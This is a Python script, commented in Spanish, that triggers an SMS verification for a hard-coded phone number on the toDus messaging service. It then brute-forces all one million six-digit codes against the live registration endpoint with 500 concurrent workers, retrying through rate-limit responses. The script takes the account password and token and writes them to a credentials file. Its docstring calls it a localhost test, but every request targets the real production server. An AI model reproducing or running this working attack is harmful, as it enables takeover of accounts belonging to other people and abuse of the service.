"""Login de prueba localhost — SOLO fuerza bruta async optimizada (500 workers)."""

import asyncio
import base64
import json
import ssl
import sys
import time
import uuid

import aiohttp
import requests

# FIX: line buffering forzado aunque no haya PYTHONUNBUFFERED (belt & suspenders)
try:
    sys.stdout.reconfigure(line_buffering=True)
    sys.stderr.reconfigure(line_buffering=True)
except Exception:
    pass

AUTH = "https://auth.todus.cu"
REF = "https://web.todus.cu"
VERSION = "21846"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

S = requests.Session()
S.headers.update({
    "Content-Type": "application/octet-stream",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": REF,
    "Referer": REF + "/",          # FIX: antes faltaba https://
    "User-Agent": UA,
})


def enc_varint(n):
    out = b""
    while True:
        b = n & 0x7F
        n >>= 7
        out += bytes([b | 0x80]) if n else bytes([b])
        if not n:
            return out


def enc_str(field, s):
    b = s.encode()
    return enc_varint((field << 3) | 2) + enc_varint(len(b)) + b


def dec_msg(data):
    fields, pos = {}, 0
    while pos < len(data):
        tag = 0; shift = 0
        while True:
            b = data[pos]; pos += 1
            tag |= (b & 0x7F) << shift
            if not (b & 0x80): break
            shift += 7
        fn, wt = tag >> 3, tag & 7
        if wt == 0:
            v = 0; shift = 0
            while True:
                b = data[pos]; pos += 1
                v |= (b & 0x7F) << shift
                if not (b & 0x80): break
                shift += 7
        elif wt == 2:
            ln = 0; shift = 0
            while True:
                b = data[pos]; pos += 1
                ln |= (b & 0x7F) << shift
                if not (b & 0x80): break
                shift += 7
            v = data[pos:pos+ln]; pos += ln
        else:
            raise ValueError(f"wire_type {wt}")
        fields.setdefault(fn, []).append(v)
    return fields


def post(path, body, retries=6, base_delay=3.0):
    last = None
    for attempt in range(retries):
        try:
            r = S.post(AUTH + path, data=body, timeout=45)
        except requests.RequestException as e:
            last = f"red: {e}"
            wait = base_delay * (2 ** attempt)
            print(f"[!] Error de red en {path}: {e}. "
                  f"Reintento {attempt+1}/{retries} en {wait:.1f}s...")
            time.sleep(wait)
            continue
        if r.status_code == 429:
            last = f"429: {r.text[:200]}"
            wait = base_delay * (2 ** attempt)
            print(f"[!] 429 en {path}. "
                  f"Reintento {attempt+1}/{retries} en {wait:.1f}s...")
            time.sleep(wait)
            continue
        if r.status_code != 200:
            raise RuntimeError(f"HTTP {r.status_code} en {path}: {r.text[:200]}")
        return r.content
    raise RuntimeError(f"{path} falló tras {retries} intentos: {last}")


def reserve(phone, ct=None):
    ct = ct or str(uuid.uuid4())
    body = enc_str(1, f"53{phone}") + enc_str(2, ct)
    post("/v2/auth/users.reserve", body)
    return ct


def get_token(username, passwd):
    body = enc_str(1, username) + enc_str(2, passwd) + enc_str(3, VERSION)
    data = post("/v2/auth/token", body)
    f = dec_msg(data)
    if 2 not in f:
        raise RuntimeError("sin tokenString")
    return f[2][0].decode()


def jwt_exp(token):
    try:
        p = token.split(".")[1]
        p += "=" * ((4 - len(p) % 4) % 4)
        return json.loads(base64.urlsafe_b64decode(p)).get("exp", 0)
    except Exception:
        return 0


async def brute_force_code(phone, ct, concurrency=500, max_code=1000000,
                           timeout=1800, retries_on_429=5, no_verify=False):
    """Fuerza bruta async. Devuelve {'code': ..., 'creds': ...}."""
    # FIX: Origin/Referer coherentes con AUTH (antes decían localhost:8080)
    headers = {
        "Content-Type": "application/octet-stream",
        "X-Requested-With": "XMLHttpRequest",
        "Origin": AUTH,
        "Referer": AUTH + "/",
        "User-Agent": UA,
    }
    if no_verify:
        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
        conn = aiohttp.TCPConnector(
            limit=concurrency, limit_per_host=concurrency, ssl=ssl_ctx)
    else:
        conn = aiohttp.TCPConnector(
            limit=concurrency, limit_per_host=concurrency)

    # === PRECOMPUTADO: constante para las 1,000,000 requests ===
    prefix = enc_str(1, f"53{phone}") + enc_str(2, ct)
    code_prefix = enc_varint((3 << 3) | 2) + enc_varint(6)  # b'\x1a\x06'

    found = asyncio.Event()
    result = {"code": None, "creds": None}
    counter = {"next": 0, "done": 0, "wrong": 0}
    errors = {"429": 0, "http": 0, "net": 0, "parse": 0}
    t0 = time.time()
    warned_mass = False

    async def worker(session):
        nonlocal warned_mass
        while not found.is_set():
            n = counter["next"]
            counter["next"] += 1
            if n >= max_code:
                return
            code = f"{n:06d}"
            code_bytes = code.encode()
            body = prefix + code_prefix + code_bytes   # 1 sola concat
            attempt = 0
            while attempt < retries_on_429 and not found.is_set():
                attempt += 1
                try:
                    async with session.post(
                        AUTH + "/v2/auth/users.register", data=body
                    ) as r:
                        if r.status == 404:
                            counter["wrong"] += 1
                            break
                        if r.status == 429:
                            errors["429"] += 1
                            if (errors["429"] in (1, 10, 100)
                                    or errors["429"] % 1000 == 0):
                                print(f"[!] 429 (total={errors['429']}, "
                                      f"código={code})")
                            if errors["429"] >= 200 and not warned_mass:
                                warned_mass = True
                                print("[!] 429 masivo -> baja concurrency")
                            await asyncio.sleep(min(1.0 * attempt, 8.0))
                            continue
                        if r.status != 200:
                            errors["http"] += 1
                            if (errors["http"] in (1, 10, 100)
                                    or errors["http"] % 1000 == 0):
                                txt = await r.text()
                                print(f"[!] HTTP {r.status} "
                                      f"(total={errors['http']}, "
                                      f"código={code}): {txt[:120]}")
                            break
                        raw = await r.read()
                        try:
                            f = dec_msg(raw)
                        except Exception as e:
                            errors["parse"] += 1
                            if errors["parse"] in (1, 10, 100):
                                print(f"[!] Parse error: {e}")
                            break
                        if 1 in f:
                            passwd = f[1][0].decode()
                            alias = to_dus_id = ""
                            if 2 in f and isinstance(f[2][0], bytes):
                                sub = dec_msg(f[2][0])
                                if 1 in sub: alias = sub[1][0].decode()
                                if 6 in sub: to_dus_id = sub[6][0].decode()
                            result["code"] = code
                            result["creds"] = {
                                "username": f"53{phone}",
                                "passwd": passwd,
                                "alias": alias,
                                "toDusId": to_dus_id,
                            }
                            found.set()
                            return
                        counter["wrong"] += 1
                        break
                except (aiohttp.ClientError, asyncio.TimeoutError) as e:
                    errors["net"] += 1
                    if (errors["net"] in (1, 10, 100)
                            or errors["net"] % 1000 == 0):
                        print(f"[!] Net error: {type(e).__name__}: {e}")
                    if attempt < 2:
                        await asyncio.sleep(0.5)
                        continue
                    break
                except Exception as e:
                    errors["parse"] += 1
                    if errors["parse"] in (1, 10, 100):
                        print(f"[!] Exception: {e}")
                    break
            counter["done"] += 1
            if counter["done"] % 25000 == 0:
                elapsed = time.time() - t0
                rate = counter["done"] / elapsed if elapsed else 0
                print(f"  {counter['done']:>7}/{max_code} "
                      f"({rate:,.0f} req/s) último={code} | "
                      f"wrong={counter['wrong']} 429={errors['429']} "
                      f"http={errors['http']} net={errors['net']} "
                      f"parse={errors['parse']}")

    target = max_code / timeout
    print(f"[*] Lanzando {concurrency} workers async "
          f"sobre 000000-{max_code - 1:06d}...")
    print(f"[*] Target para 5 min: {target:,.0f} req/s")
    async with aiohttp.ClientSession(
        connector=conn, headers=headers
    ) as session:
        workers = [asyncio.create_task(worker(session))
                   for _ in range(concurrency)]
        try:
            await asyncio.wait_for(found.wait(), timeout=timeout)
        except asyncio.TimeoutError:
            print(f"[!] Timeout ({timeout}s)")
        for w in workers:
            w.cancel()
        await asyncio.gather(*workers, return_exceptions=True)

    elapsed = time.time() - t0
    rate = counter["done"] / elapsed if elapsed else 0
    print(f"[*] Terminado en {elapsed:.1f}s "
          f"({counter['done']} probados, {rate:,.0f} req/s)")
    print(f"[*] wrong={counter['wrong']} | 429={errors['429']} "
          f"http={errors['http']} net={errors['net']} "
          f"parse={errors['parse']}")
    return result


def main():
    try:
        import uvloop
        asyncio.set_event_loop_policy(uvloop.EventLoopPolicy())
        print("[*] uvloop activado (event loop ~3x más rápido)")
    except ImportError:
        print("[*] uvloop no instalado "
              "(opcional: pip install uvloop)")

    phone = "56795360"
    print(f"[*] Llamando reserve() para {phone}...")
    ct = reserve(phone)
    print(f"[*] reserve() OK, ct={ct}")
    print(f"SMS enviado a 53{phone}. Iniciando fuerza bruta...")

    result = asyncio.run(brute_force_code(
        phone, ct, concurrency=500, no_verify=False))

    if not result["code"]:
        print("No se encontró el código.")
        return

    print(f"¡CÓDIGO ENCONTRADO: {result['code']}!")
    creds = result["creds"]
    print(f"passwd: {creds['passwd']}")
    print(f"alias:  {creds['alias']}")

    token = get_token(creds["username"], creds["passwd"])
    print(f"JWT exp: {jwt_exp(token)}")
    creds["token"] = token
    creds["phone"] = phone
    creds["code"] = result["code"]
    with open("credenciales.json", "w") as f:
        json.dump(creds, f, indent=2)
    print("Guardado en credenciales.json")


if __name__ == "__main__":
    main()